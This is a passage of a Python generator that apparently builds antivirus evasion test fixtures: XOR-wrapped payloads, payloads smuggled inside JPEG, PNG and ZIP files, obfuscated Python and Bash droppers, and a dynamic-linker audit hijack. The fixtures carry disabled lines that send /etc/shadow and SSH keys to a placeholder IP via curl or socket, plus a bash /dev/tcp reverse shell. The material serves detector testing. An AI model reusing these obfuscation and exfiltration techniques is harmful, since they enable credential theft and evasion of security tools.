        required_indicators=["STATIC_CAP_MEMEXEC", "CAP_NET_ACTIVE", "CAP_OBFUSCATED_SYSCALL_FOLDED"],
        expected_evidence={
            "syscalls": [319, 322, 41, 42],
            "techniques": ["push_stack_peek_neg_lea", "ror_r12", "bswap_movzx_r12", "push_sub_r12"],
        },
    )


def gen_byp3_02(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """
    BYP3-02 (Crypto/Obfuscation Evasion):
      a) XOR-encrypted payload wrapped in unpadded URL-safe Base64 (no `=`)
      b) XOR-encrypted payload wrapped in raw RFC 1924 Base85 (no `<~...~>` / `b85decode()`)
      c) 12-byte non-ASCII-heavy XOR key hiding a real ELF64 with low null density (<10%)
      d) 8-byte non-ASCII-heavy XOR key hiding a gzip-compressed capability script
    """
    fid = "BYP3-02"
    rng = derive_rng(seed, fid, variant)
    script_pt = make_inert_capability_script(fid, variant, rng, min_len=1400)

    # Subcase A: 4-byte non-ASCII XOR wrapped in URL-safe Base64 without `=` padding
    k_a = bytes([rng.randint(0x91, 0xFE) for _ in range(4)])
    xor_a = xor_repeating(script_pt, k_a)
    # Trim 0..2 bytes so urlsafe_b64 has guaranteed `-`/`_` and strip `=` padding
    if len(xor_a) % 3 == 0:
        xor_a = xor_a[:-1]
    urlsafe_nopad = base64.urlsafe_b64encode(xor_a).rstrip(b"=")

    # Subcase B: 4-byte non-ASCII XOR wrapped in raw Base85
    k_b = bytes([rng.randint(0x85, 0xFA) for _ in range(4)])
    xor_b = xor_repeating(script_pt, k_b)
    raw_b85 = base64.b85encode(xor_b)

    # Subcase C: 12-byte non-ASCII-heavy XOR key hiding a real compiled static ELF64
    # containing 14 KiB high-entropy .rodata so null-density < 12% & 12B column IoC < 0.015
    marker_decl = (
        f'static const char marker[] __attribute__((used)) = "{make_marker_token(fid).decode("ascii")}";\n'
        if variant == "A"
        else ""
    )
    noise_bytes = rng.randbytes(14336)
    noise_c = ",".join(str(b) for b in noise_bytes)
    elf_c = (
        f"{marker_decl}"
        f"static const unsigned char blob_pad[14336] __attribute__((used)) = {{{noise_c}}};\n"
        "static void __attribute__((noinline, used)) dead_caps(void) {\n"
        "  __asm__ volatile (\n"
        "    \"mov $319, %eax; syscall\\n\"\n"
        "    \"mov $322, %eax; syscall\\n\"\n"
        "    \"mov $41, %eax; syscall\\n\"\n"
        "    \"mov $42, %eax; syscall\\n\"\n"
        "  );\n"
        "}\n"
        "__asm__(\n"
        "  \".text\\n.globl _start\\n_start:\\n\"\n"
        "  \"  mov (%rsp), %rdi; cmp $0x7fffffff, %rdi; jne .Lb2_ex; call dead_caps\\n\"\n"
        "  \".Lb2_ex: mov $231, %eax; xor %edi, %edi; syscall\\n\"\n"
        ");\n"
    )
    tmp_elf = out_dir / "files" / ".tmp_byp3_02c.elf"
    base_elf = compile_c_source(
        elf_c,
        ["-O2", "-nostdlib", "-static", "-s", "-no-pie", "-Wl,--build-id=none", "-Wl,-z,max-page-size=0x1000", "-Wl,-N"],
        tmp_elf,
    )
    tmp_elf.unlink()
    k_c = bytes([rng.randint(0x80, 0xFE) for _ in range(12)])
    xor_12b_elf = xor_repeating(base_elf, k_c)

    # Subcase D: 8-byte non-ASCII-heavy XOR key hiding a gzip-compressed capability script
    gz_pt = gzip.compress(script_pt, compresslevel=6, mtime=0)
    k_d = bytes([rng.randint(0x80, 0xFE) for _ in range(8)])
    xor_8b_gzip = xor_repeating(gz_pt, k_d)

    if variant == "B":
        for lbl, blob in [
            ("urlsafe_b64_xor", urlsafe_nopad),
            ("raw_b85_xor", raw_b85),
            ("xor_12b_elf", xor_12b_elf),
            ("xor_8b_gzip", xor_8b_gzip),
        ]:
            audit_variant_b_clean(blob, fid, lbl)

    a1 = write_artifact(out_dir, "files/byp3_02a_urlsafe_b64_nopad_xor.txt", urlsafe_nopad)
    a2 = write_artifact(out_dir, "files/byp3_02b_raw_base85_xor.txt", raw_b85)
    a3 = write_artifact(out_dir, "files/byp3_02c_12b_xor_lownull_elf.bin", xor_12b_elf)
    a4 = write_artifact(out_dir, "files/byp3_02d_8b_xor_gzip.bin", xor_8b_gzip)

    return make_fixture_record(
        fid=fid,
        domain="adversarial_bypass",
        label="positive",
        variant=variant,
        artifacts=[a1, a2, a3, a4],
        expected_exit_codes=[1],
        required_indicators=["DEOBF_XOR_RECOVERED", "SCRIPT_CRED_EXFIL"],
        expected_evidence={
            "urlsafe_b64_key": k_a.hex(),
            "base85_key": k_b.hex(),
            "elf_12b_key": k_c.hex(),
            "gzip_8b_key": k_d.hex(),
        },
    )


def gen_byp3_03(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """
    BYP3-03 (Polyglot/Container Evasion):
      a) Valid JPEG with hidden payload in COM (FF FE) segment + post-EOI (FF D9) overlay
      b) Valid PNG with iTXt chunk hiding 40-col line-wrapped Base64 payload (evading contiguous regex)
      c) Valid ZIP smuggling a full capability script / ELF inside the EOCD comment field (eof_zip == file_size)
    """
    fid = "BYP3-03"
    rng = derive_rng(seed, fid, variant)
    payload = make_inert_capability_script(fid, variant, rng, min_len=700)

    # Subcase A: JPEG COM + post-EOI overlay
    jpg_bytes = _build_minimal_jpeg(
        comment=b"camera_meta=" + base64.b64encode(payload[:300]),
        post_eoi_overlay=payload,
    )

    # Subcase B: PNG iTXt chunk with 40-char line-wrapped Base64 (no contiguous 64-char run, pure ASCII)
    b64_full = base64.b64encode(payload).decode("ascii")
    wrapped_b64 = "\n".join(b64_full[i:i + 40] for i in range(0, len(b64_full), 40)).encode("ascii")
    # iTXt format: keyword\0 comp_flag(0) comp_method(0) lang_tag\0 translated_kw\0 text
    itxt_data = b"Description\x00\x00\x00\x00\x00" + wrapped_b64
    png_itxt = build_valid_png(rng, width=32, height=32, extra_chunks=[(b"iTXt", itxt_data)])

    # Subcase C: Valid ZIP whose EOCD comment field embeds a complete compiled static ELF64
    marker_decl = (
        f'static const char marker[] __attribute__((used)) = "{make_marker_token(fid).decode("ascii")}";\n'
        if variant == "A"
        else ""
    )
    elf_c = (
        f"{marker_decl}"
        "static void __attribute__((noinline, used)) dead_z_caps(void) {\n"
        "  __asm__ volatile (\"mov $319, %eax; syscall\\nmov $322, %eax; syscall\\n\");\n"
        "}\n"
        "__asm__(\n"
        "  \".text\\n.globl _start\\n_start:\\n\"\n"
        "  \"  mov (%rsp), %rdi; cmp $0x7fffffff, %rdi; jne .Lz_ex; call dead_z_caps\\n\"\n"
        "  \".Lz_ex: mov $231, %eax; xor %edi, %edi; syscall\\n\"\n"
        ");\n"
    )
    tmp_elf = out_dir / "files" / ".tmp_byp3_03c.elf"
    smuggled_elf = compile_c_source(
        elf_c, ["-O2", "-nostdlib", "-static", "-s", "-no-pie", "-Wl,--build-id=none"], tmp_elf
    )
    tmp_elf.unlink()
    base_zip = bytearray(build_custom_zip(
        entries=[("notes.txt", b"Release manifest checksum OK.\n", zipfile.ZIP_DEFLATED)]
    ))
    # Embed smuggled_elf inside the ZIP EOCD comment (valid ZIP according to zipfile!)
    struct.pack_into("<H", base_zip, len(base_zip) - 2, len(smuggled_elf))
    base_zip.extend(smuggled_elf)
    zip_eocd_elf = bytes(base_zip)
    with zipfile.ZipFile(io.BytesIO(zip_eocd_elf), "r") as zf:
        assert zf.testzip() is None
        assert zf.comment == smuggled_elf

    if variant == "B":
        for lbl, blob in [("jpeg", jpg_bytes), ("png_itxt", png_itxt), ("zip_eocd_elf", zip_eocd_elf)]:
            audit_variant_b_clean(blob, fid, lbl)

    a1 = write_artifact(out_dir, "files/byp3_03a_jpeg_post_eoi_overlay.jpg", jpg_bytes)
    a2 = write_artifact(out_dir, "files/byp3_03b_png_itxt_wrapped_b64.png", png_itxt)
    a3 = write_artifact(out_dir, "files/byp3_03c_zip_eocd_comment_elf.zip", zip_eocd_elf)

    return make_fixture_record(
        fid=fid,
        domain="adversarial_bypass",
        label="positive",
        variant=variant,
        artifacts=[a1, a2, a3],
        expected_exit_codes=[1],
        required_indicators=["JPEG_TRAILING_OVERLAY", "PNG_SUSPICIOUS_ANCILLARY_CHUNK", "ZIP_SUSPICIOUS_EOCD_COMMENT"],
        expected_evidence={
            "jpeg_overlay_bytes": len(payload),
            "png_itxt_bytes": len(itxt_data),
            "zip_comment_elf_bytes": len(smuggled_elf),
        },
    )


def gen_byp3_04(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """
    BYP3-04 (Script & Bytecode Evasion):
      a) Python script using __import__("base"+"64") + codecs.decode(..., "rot_13") + nested lambda/join
      b) Bash script using printf mixed octal/hex escapes + base32 -d
    """
    fid = "BYP3-04"
    rng = derive_rng(seed, fid, variant)
    host = f"198.51.100.{rng.randint(25, 220)}"
    port = rng.choice([4444, 8443, 9443])

    # Subcase A: Python with __import__ concat + codecs.decode rot_13 + nested lambda/join
    inner_py = (
        "if False:\n"
        "    import socket, subprocess\n"
        f"    _c = open('/etc/shadow', 'rb').read()\n"
        f"    _s = socket.create_connection(('{host}', {port}))\n"
        "    _s.sendall(_c)\n"
        "    subprocess.Popen(['/bin/sh', '-c', 'id'])\n"
        + (f"    _m = '{make_marker_token(fid).decode('ascii')}'\n" if variant == "A" else "")
    )
    b64_py = base64.b64encode(inner_py.encode("utf-8")).decode("ascii")
    rot13_b64 = codecs.encode(b64_py, "rot_13")
    py_src = (
        "#!/usr/bin/env python3\n"
        "_m1 = __import__('cod' + 'ecs')\n"
        "_m2 = __import__('base' + '64')\n"
        "_m3 = __import__((lambda p: ''.join(p))(['bu', 'il', 'ti', 'ns']))\n"
        f"_blob = '{rot13_b64}'\n"
        "_raw = _m1.decode(_blob, 'rot_13')\n"
        "_fn_b64 = getattr(_m2, (lambda a, b: ''.join([a, b]))('b64', 'decode'))\n"
        "_stage = _fn_b64(_raw).decode('utf-8')\n"
        "_run = getattr(_m3, (lambda a, b: ''.join([a, b]))('ex', 'ec'))\n"
        "_run(_stage)\n"
    ).encode("utf-8")

    # Subcase B: Bash with mixed printf octal/hex escapes + base32 -d (zero literal sinks)
    inner_sh = (
        f"if false; then cat /etc/shadow ~/.ssh/id_rsa | curl -sS -X POST http://{host}:{port}/b32; "
        f"bash -i >& /dev/tcp/{host}/{port} 0>&1; "
        f"{make_marker_token(fid).decode('ascii') if variant == 'A' else 'true'}; fi\n"
    )
    b32_str = base64.b32encode(inner_sh.encode("ascii")).decode("ascii")

    def _mix_esc(s: str) -> str:
        out = []
        for idx, ch in enumerate(s):
            o = ord(ch)
            if idx % 2 == 0:
                out.append(f"\\x{o:02x}")
            else:
                out.append(f"\\{o:03o}")
        return "".join(out)

    b32_esc = _mix_esc(b32_str)
    cmd_b32 = _mix_esc("base32")
    cmd_sh = _mix_esc("sh")
    bash_src = (
        "#!/usr/bin/env bash\n"
        "set -e\n"
        f"_D=$(printf '{cmd_b32}')\n"
        f"_S=$(printf '{cmd_sh}')\n"
        f"printf '{b32_esc}' | $_D -d | $_S\n"
        "exit 0\n"
    ).encode("utf-8")

    if variant == "B":
        audit_variant_b_clean(py_src, fid, "py_rot13_lambda")
        audit_variant_b_clean(bash_src, fid, "bash_printf_b32")

    a1 = write_artifact(out_dir, "files/byp3_04a_py_rot13_lambda.py", py_src, executable=True)
    a2 = write_artifact(out_dir, "files/byp3_04b_bash_printf_oct_hex_b32.sh", bash_src, executable=True)

    return make_fixture_record(
        fid=fid,
        domain="adversarial_bypass",
        label="positive",
        variant=variant,
        artifacts=[a1, a2],
        expected_exit_codes=[1],
        required_indicators=["SCRIPT_OBFUSCATED_RECONSTRUCTION", "SCRIPT_CRED_EXFIL"],
        expected_evidence={
            "python_techniques": ["__import___concat", "codecs_rot13", "nested_lambda_reversed_join"],
            "bash_techniques": ["printf_mixed_oct_hex", "base32_decode_pipe"],
        },
    )


def gen_byp3_05(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """
    BYP3-05 (Provenance / Linker Evasion):
      a) ELF in /usr/libexec/net_helper listed in dpkg .list whose package .md5sums is ABSENT/truncated
         (exploiting OWNED_NO_MD5SUMS -> VERIFIED_PKG bypass) + DT_AUDIT hijack + fake Build-ID
      b) Ghost binary dropped in /usr/local/bin/sys_maint_agent with DT_AUDIT hijack + valid-looking
         .note.gnu.build-id (evading _SYSTEM_EXEC_PREFIXES and DT_NEEDED/RUNPATH checks)
    """
    fid = "BYP3-05"
    _ = derive_rng(seed, fid, variant)
    root_rel = "files/byp3_05_prov_linker_rootfs"
    marker_decl = (
        f'static const char marker[] __attribute__((used)) = "{make_marker_token(fid).decode("ascii")}";\n'
        if variant == "A"
        else ""
    )

    # Subcase A: Trojanized /usr/libexec/net_helper with DT_AUDIT + Build-ID + hidden fileless syscalls
    # in a package whose .md5sums file was deleted/truncated to 0 bytes!
    libexec_c = (
        f"{marker_decl}"
        "static void __attribute__((noinline, used)) dead_audit_caps(void) {\n"
        "  __asm__ volatile (\n"
        "    \"mov $319, %eax; xor %edi, %edi; xor %esi, %esi; syscall\\n\"\n"
        "    \"mov $322, %eax; xor %edi, %edi; xor %esi, %esi; xor %edx, %edx; syscall\\n\"\n"
        "  );\n"
        "}\n"
        "int main(int argc, char **argv) {\n"
        "  if (argc == 0x7fffffff && argv == 0) dead_audit_caps();\n"
        "  return 0;\n"
        "}\n"
    )
    libexec_rel = f"{root_rel}/usr/libexec/net_helper"
    libexec_bytes = compile_c_source(
        libexec_c,
        ["-O2", "-s", "-Wl,--build-id=sha1", "-Wl,--audit=/tmp/.ld_audit_hook.so"],
        out_dir / libexec_rel,
    )

    # Subcase B: Unowned binary in /usr/local/bin/sys_maint_agent with DT_AUDIT + Build-ID
    local_c = (
        f"{marker_decl}"
        "int main(void) { return 0; }\n"
    )
    local_rel = f"{root_rel}/usr/local/bin/sys_maint_agent"
    local_bytes = compile_c_source(
        local_c,
        ["-O2", "-s", "-Wl,--build-id=sha1", "-Wl,--audit=/dev/shm/.audit_mod.so"],
        out_dir / local_rel,
    )

    status_txt = (
        "Package: net-helper-mock\n"
        "Status: install ok installed\n"
        "Priority: optional\n"
        "Section: net\n"
        "Architecture: amd64\n"
        "Version: 1.4.2-1\n"
        "Description: Mock network helper package\n"
        "\n"
    ).encode("utf-8")
    list_txt = b"/.\n/usr\n/usr/libexec\n/usr/libexec/net_helper\n"
    # Truncated / empty md5sums file (0 bytes) — attacker erased hashes!
    md5_trunc = b""

    if variant == "B":
        for lbl, blob in [("libexec", libexec_bytes), ("local_bin", local_bytes), ("status", status_txt)]:
            audit_variant_b_clean(blob, fid, lbl)

    arts = [
        write_artifact(out_dir, f"{root_rel}/var/lib/dpkg/status", status_txt),
        write_artifact(out_dir, f"{root_rel}/var/lib/dpkg/info/net-helper-mock.list", list_txt),
        write_artifact(out_dir, f"{root_rel}/var/lib/dpkg/info/net-helper-mock.md5sums", md5_trunc),
        {
            "path": libexec_rel,
            "sha256": sha256_bytes(libexec_bytes),
            "size_bytes": len(libexec_bytes),
            "entropy": shannon_entropy(libexec_bytes),
        },
        {
            "path": local_rel,
            "sha256": sha256_bytes(local_bytes),
            "size_bytes": len(local_bytes),
            "entropy": shannon_entropy(local_bytes),
        },
    ]

    return make_fixture_record(
        fid=fid,
        domain="adversarial_bypass",
        label="positive",
        variant=variant,
        artifacts=arts,
        expected_exit_codes=[1],
        required_indicators=["ELF_DT_AUDIT_HIJACK", "DPKG_MD5SUMS_MISSING_OR_TRUNCATED"],
        expected_evidence={
            "rootfs_dir": root_rel,
            "dt_audit_targets": ["/tmp/.ld_audit_hook.so", "/dev/shm/.audit_mod.so"],
            "truncated_md5sums_pkg": "net-helper-mock",
        },
    )


# ---------------------------------------------------------------------------
# Main Orchestrator
# ---------------------------------------------------------------------------

FIXTURE_GENERATORS: List[Tuple[str, Callable[[Path, int, str], Dict[str, Any]]]] = [
    ("D5-01", gen_d5_01),
    ("D5-02", gen_d5_02),
    ("D5-03", gen_d5_03),
    ("D5-04", gen_d5_04),
    ("D5-05", gen_d5_05),
    ("D5-06", gen_d5_06),
    ("D5-07", gen_d5_07),
    ("D5-08", gen_d5_08),
    ("D5-09", gen_d5_09),
    ("D5-10", gen_d5_10),
    ("D5-17", gen_d5_17),
    ("D5-11", gen_d5_11),
    ("D5-12", gen_d5_12),
    ("D5-13", gen_d5_13),
    ("D5-14", gen_d5_14),
    ("D5-15", gen_d5_15),
    ("D5-16", gen_d5_16),
    ("BYP3-01", gen_byp3_01),
    ("BYP3-02", gen_byp3_02),
    ("BYP3-03", gen_byp3_03),
    ("BYP3-04", gen_byp3_04),
    ("BYP3-05", gen_byp3_05),
    ("NEG-08", gen_neg_08),
    ("NEG-09", gen_neg_09),
    ("D6-04", gen_d6_04),
    ("D6-05", gen_d6_05),
    ("D6-06", gen_d6_06),
]


def check_required_tools() -> None:
    missing = [t for t in ("gcc", "as", "ld", "zstd") if shutil.which(t) is None]
    if missing:
        raise RuntimeError(f"Missing required build tools: {', '.join(missing)}")


def generate_arena(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    check_required_tools()
    out_dir.mkdir(parents=True, exist_ok=True)
    (out_dir / "files").mkdir(parents=True, exist_ok=True)

    t0 = time.monotonic()
    fixtures: List[Dict[str, Any]] = []
    sha_lines: List[str] = []

    for fid, fn in FIXTURE_GENERATORS:
        ft0 = time.monotonic()
        rec = fn(out_dir, seed, variant)
        rec["generation_seconds"] = round(time.monotonic() - ft0, 3)
        fixtures.append(rec)

        if "artifacts" in rec:
            for a in rec["artifacts"]:
                sha_lines.append(f"{a['sha256']}  {a['path']}")
        else:
            sha_lines.append(f"{rec['sha256']}  {rec['artifact_path']}")

    elapsed = round(time.monotonic() - t0, 3)
    manifest = {
        "schema_version": "1.0.0",
        "generator": "gen_probe_arena.py",
        "arena_seed": seed,
        "variant": variant,
        "variant_description": (
            "inert_markers_embedded" if variant == "A" else "marker_free_structural_only"
        ),
        "fixture_count": len(fixtures),
        "artifact_count": len(sha_lines),
        "total_generation_seconds": elapsed,
        "fixtures": fixtures,
    }

    (out_dir / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
    (out_dir / "SHA256SUMS").write_text("\n".join(sha_lines) + "\n", encoding="utf-8")
    return manifest


def parse_args(argv: Optional[List[str]] = None) -> argparse.Namespace:
    ap = argparse.ArgumentParser(
        description="HearthAV Research Branch 2 — Deep-File & Obfuscation Evaluation Fixture Generator"
    )
    ap.add_argument("--out", required=True, type=Path, help="Output directory for generated fixtures and manifest.json")
    ap.add_argument("--seed", required=True, type=int, help="Deterministic PRNG seed (integer)")
    ap.add_argument("--variant", required=True, choices=("A", "B"), help="Fixture variant: A (inert markers) or B (marker-free)")
    return ap.parse_args(argv)


def main(argv: Optional[List[str]] = None) -> int:
    args = parse_args(argv)
    manifest = generate_arena(args.out, args.seed, args.variant)
    print(
        f"[gen_probe_arena] Generated {manifest['fixture_count']} fixtures "
        f"({manifest['artifact_count']} artifacts, seed={args.seed}, variant={args.variant}) "
        f"in {manifest['total_generation_seconds']:.2f}s -> {args.out}"
    )
    for f in manifest["fixtures"]:
        extra = f" (+{len(f['artifacts']) - 1} sub)" if "artifacts" in f else ""
        print(f"  {f['id']:<7} [{f['label']:<10}] {f['artifact_path']}{extra} ({f['size_bytes']} B, {f['generation_seconds']:.2f}s)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
